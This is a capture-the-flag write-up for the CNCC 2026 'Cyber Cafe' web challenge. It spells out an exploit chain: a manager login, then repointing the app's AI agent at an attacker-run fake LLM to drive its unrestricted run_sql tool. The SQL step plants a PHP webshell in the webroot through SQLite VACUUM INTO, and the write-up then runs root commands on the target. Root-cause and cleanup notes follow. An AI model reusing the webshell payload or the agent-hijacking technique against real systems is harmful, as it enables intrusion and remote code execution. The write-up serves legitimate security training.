---
title: "Cyber Cafe"
ctf: "CNCC 2026"
category: web
difficulty: hard
flag_format: "MPTC{...}"
author: "lysophavin18"
---

# Cyber Cafe (500) — CNCC 2026 Final Round

> **Flag:** `MPTC{remote_desktop_no_desktop_required}`

## 1. Initial information

- **CTF:** CNCC 2026 — Final Round
- **Category:** Web
- **Points:** 500
- **Target:** `http://13.250.10.247:8103` (resolved via `curl https://challenges.cncc-2026.xyz/32 -H "Authorization: <ctfd token>"`)

Same application stack as **OVERCLOCK** (FrankenPHP front-end + Go API), but the privilege-escalation
half is pre-solved: the supplied credential `james.sok` / `oc168` is already `STOREMANAGER` (uid 1).
The whole challenge here is the manager → RCE half of the chain.

## 2. Chain

1. `POST /api/v1/auth/login` → obtain a `STOREMANAGER` JWT.
2. `PUT /api/v1/manager/assistant/config` — repoint the OpenAI-compatible `base_url` at our own
   ngrok tunnel (`fake_llm.py` serving on `:9000`). This makes us the model driving the app's
   `eino` ReAct agent.
3. The agent's first request leaks its available tools; `run_sql` turns out to be **unrestricted**
   (compare with the cashier-facing `/api/v1/cashier/sql`, which still refuses anything but
   `SELECT`/`UPDATE` — a `VACUUM` sent there returns `only SELECT and UPDATE are permitted`).
4. Drive the agent (`drive.py`) to issue two `run_sql` tool calls:
   ```
   run_sql: INSERT INTO notes (author_id, body) VALUES (1, '<?php system($_GET["c"]); ?>')
   run_sql: VACUUM main INTO '/app/public/oc_diag2.php'
   ```
   (the `notes` table schema here is `(id, author_id, body, created_at, deleted_at)` — no `title`
   column, unlike OVERCLOCK.)
5. SQLite's `VACUUM INTO` writes a full copy of the database — including our PHP payload row — to
   a file inside the public webroot. FrankenPHP happily executes that dropped `.php` file, running
   as root:
   ```
   curl 'http://13.250.10.247:8103/oc_diag2.php?c=id'                # uid=0(root)
   curl 'http://13.250.10.247:8103/oc_diag2.php?c=cat%20/flag.txt'   # MPTC{remote_desktop_no_desktop_required}
   ```
   `/flag.txt` is `-r--r--r-- root root`, 40 bytes.

## 3. Root cause

- The manager-configurable LLM `base_url` lets any `STOREMANAGER` redirect the agent's model
  backend to an attacker-controlled server, turning the agent into a fully attacker-driven tool
  executor (no actual LLM needed — `fake_llm.py` just replays scripted `tool_calls`).
- The agent-facing `run_sql` tool has no statement allowlist (unlike the human-facing cashier SQL
  endpoint), so it accepts `VACUUM ... INTO`, which SQLite will happily use to write an arbitrary
  file — including into the PHP-executable webroot.

## 4. Cleanup performed during the engagement

- Removed dropped webshells: `rm -f /app/public/oc_diag.php /app/public/oc_diag2.php` (both now
  302 → `/login`).
- `DELETE FROM notes WHERE body LIKE '%<?php%'`.
- Restored the assistant `base_url` to the value found on arrival
  (`https://webhook.site/132ca518-...`, apparently left by another player).
- Stopped the local fake-LLM server and ngrok tunnel.

## 5. Files

- `fake_llm.py` — fake OpenAI-compatible API; serves scripted `tool_calls` from `plan.json` and
  logs the agent's requests (including tool results) to `agent_log.jsonl`.
- `drive.py` — queues one tool call, fires one chat turn, prints the tool result.
- `agent_log.jsonl` — captured transcript of the agent's requests during the run.
